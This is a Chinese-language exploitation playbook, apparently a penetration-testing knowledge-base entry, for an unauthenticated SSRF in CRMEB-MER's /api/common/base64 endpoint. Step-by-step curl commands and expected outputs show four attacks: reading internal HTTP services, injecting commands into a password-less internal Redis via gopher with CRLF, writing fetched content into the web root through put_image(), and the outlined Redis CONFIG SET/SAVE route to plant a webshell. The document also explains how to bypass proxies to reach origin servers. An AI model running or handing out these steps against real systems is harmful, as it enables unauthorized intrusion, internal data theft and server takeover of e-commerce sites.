# CRMEB /api/common/base64 免登录 SSRF → gopher 注入内网无口令 Redis + put_image 把取回内容写入 Web 根

## 结论与边界（先看这里）
- **成立**：`POST /api/common/base64` 免登录（无 Cookie / X-Token / Authorization），参数 `image` 被服务端当作 URL 取数，取回内容原样以 `data:image/...;base64,...` 回显 → 任意内网 HTTP 服务可读（实测 127.0.0.1:80 内部页面，5.3MB base64）。
- **成立**：`gopher://` 包装器可用，URL 中的 `%0d%0a` 被解码为 CRLF，可向 `127.0.0.1:6379` 注入 Redis 命令；用阻塞命令 `BLPOP key 2` 的耗时差异证明 Redis **无口令**（有口令会立即 `-NOAUTH`，关闭端口 <0.1s）。
- **成立**：取数失败分支调用 `put_image()`，把取回的 URL 内容 `readfile` 后写入相对路径 `public/uploads/qrcode/<time()>.jpg`，可从 Web 直接访问 → SSRF 升级为 **Web 根任意内容写入**；但后缀被强制为 `.jpg`，不能直接落地可执行脚本。
- **未完成（本目标）**：未取得 webroot 绝对路径，故未做「Redis CONFIG SET dir/dbfilename → 写马」的收尾；`file://` 被应用层显式拒绝，`php://` 被扩展名闸门挡住，云元数据地址不可达。

> 同产品同接口还有另一个独立原语（`PHAR://` 大小写绕过黑名单 → 服务端解析 phar 并落盘），见知识库条目 `crmeb-mer-common-base64-phar-uppercase-bypass-server-side-ph`，本条不覆盖它。

## 前置条件
1. 目标为 CRMEB-MER 系（H5/多商户版），`/api/common/base64` 直连可达。
2. 出网方式：**必须** `curl --noproxy '*'`；需要打真实源站时用 `--resolve <域名>:443:<源站IP>`（平台代理会改源 IP、按 Host 分流，常造成 403/空包/TLS 重置的假阴性）。
3. 无需任何账号、Cookie、X-Token。
4. 目标服务端能访问 `127.0.0.1` 的 HTTP(80) 与 Redis(6379)。

## 一、基线：确证「服务端取数并回显」（SSRF 回显成立）
```bash
curl -sS --noproxy '*' -w '\n[HTTP %{http_code} | %{size_download}B | %{time_total}s]\n' \
  -H 'Content-Type: application/json' \
  -d '{"image":"http://127.0.0.1:80/<任意内部路径，例如首页或一张已存在的静态图>"}' \
  'https://<TARGET>/api/common/base64'
```
期望：
- `HTTP 200`，body 形如 `{"status":200,"message":"success","data":{"code":"","image":"data:image/jpeg;base64,...."}}`
- 把 `data.image` 去掉前缀后 base64 解码，内容即内部服务返回的页面/文件；实测 5,343,207B。
- 参数也可用表单体：`-d 'image=http://127.0.0.1:80/...'`。
- 若 `data.image` 为空且响应里有落盘迹象，说明走的是 `put_image()` 分支（见第三节）。

## 二、gopher → 内网 Redis 无口令 + CRLF 命令注入（时间判据）
```bash
# 阳性：6379 若开放且无口令，BLPOP 会把连接阻塞 2 秒
curl -sS --noproxy '*' -w '\n[HTTP %{http_code} | %{time_total}s]\n' \
  -H 'Content-Type: application/json' \
  -d '{"image":"gopher://127.0.0.1:6379/_BLPOP%20i<随机串>nonexist%202%0d%0aQUIT%0d%0a"}' \
  'https://<TARGET>/api/common/base64'

# 阴性对照：同一路径指向一个关闭端口，应立即返回
# {"image":"gopher://127.0.0.1:6399/_PING"}
```
判据：
- `%20` = 空格，`%0d%0a` 被解码成 CRLF → 两条独立 Redis 命令（`BLPOP key 2` + `QUIT`）。
- **耗时 ≈2s**（实测 2.139s）且 body 为 `{"status":200,...,"image":""}` ⇒ Redis 开放、无口令、命令被真实执行（BLPOP 阻塞生效）。
- 关闭端口对照 **<0.1s**（实测 0.09s）。
- 若 Redis 配了口令：命令会立刻返回 `-NOAUTH Authentication required.`，耗时不增加 —— 别把「快速返回」误判成通道不存在，要看错误文本/耗时两者。
- 该通道即「对内部 Redis 的任意命令注入」：可继续发 `CONFIG SET dir /path`、`CONFIG SET dbfilename x.php`、`SET k '<payload>'`、`SAVE` 尝试写马，前提是知道 webroot 绝对路径。

## 三、put_image() → Web 根任意内容写入（后缀强制 .jpg）
```bash
# 让服务端去取一个内部地址（内容可辨认即可，例如内部 nginx 的 404 页）
curl -sS --noproxy '*' -D hdr.txt -H 'Content-Type: application/json' \
  -d '{"image":"http://127.0.0.1:80/<内部路径>"}' \
  'https://<TARGET>/api/common/base64'
# 期望 body: {"status":200,"message":"success","data":{"code":"","image":false}}

# 文件名 = 响应头 Date 的 epoch 秒（服务端 time()），不是本机请求时间
EPOCH=$(date -u -d "$(grep -i '^date:' hdr.txt | cut -d' ' -f2-)" +%s)
curl -sS --noproxy '*' -w '\n[HTTP %{http_code} | %{size_download}B]\n' \
  "https://<TARGET>/uploads/qrcode/${EPOCH}.jpg"
```
判据：
- API 返回 `"image":false` ⇒ 服务端没能把内容转成图片，落到了 `put_image()` 回写分支。
- `GET /uploads/qrcode/<epoch>.jpg` 返回 `HTTP 200`，正文与第一步取回的内部页面逐字节一致（实测 574B `<!DOCTYPE html>…<title>…</title>`）⇒ **服务端取回的任意内容被原样写进 Web 根**。
- 受限点：路径固定 `public/uploads/qrcode/`，扩展名固定 `.jpg`（`put_image()` 以 `time()` 命名），不能靠改名变成 `.php`/`.html` 执行；这个原语的价值是「可控内容托管 + 配合解析链/存储型 XSS/图片马」，不是直接 getshell。
- 若内容本身是合法图片且转换成功，会返回 `data:image/...;base64`（只回显、不落盘），此时不要按写入成功上报。

## 四、已证否 / 边界（别再重复踩）
| 尝试 | 结果 | 结论 |
|---|---|---|
| `file:///etc/hostname` | `400 {"status":400,"message":"系统错误"}` | 应用层显式拒绝 file 包装器，读不了本地文件 |
| `php://filter/convert.base64-encode/resource=...` | `image:""`，无落盘 | 被 `checkSuffix()`/扩展名闸门挡住，且落点只允许 `.jpg` |
| `http://169.254.169.254/latest/meta-data/`、`http://100.100.100.200/latest/meta-data/` | ~9.09s 超时后 `image:""` | 元数据不可达；顺带确认取数超时≈9s（可用于判断「主机可达但端口不回」） |
| 直接要 webroot 绝对路径 | 未取得 | 因此未做 Redis 写马收尾，勿在报告里写"已 RCE" |

## 失败时的常见原因
- **本机有 HTTP 代理**：请求被改写/按 Host 分流，返回代理页或 TLS 重置 → 一律 `--noproxy '*'`，必要时 `--resolve` 直连源站 IP。
- **gopher 立刻返回**：先看是不是 `-NOAUTH`（有口令）；再查端口是否真的开（用关闭端口做耗时对照）。别只看 body（多数情况 body 都是 `image:""`）。
- **落盘 404**：文件名算错。取 API 响应头 `Date`（GMT）换算成 epoch，或直接把响应头里的时间戳 + 本机时钟偏差 ±2s 全试一遍；也确认 `/uploads/qrcode/` 未被 nginx 限制。
- **接口 404/空 body**：目标不是 CRMEB-MER，或 `/api` 前缀被改写；先从 H5 主 bundle 里 grep `common/base64`、`auth/apple` 等路由确认框架。
- **想执行**：`.jpg` 固定后缀是硬限制；转去组合「同站任意扩展名上传端点」或本条知识库中 phar 解析链。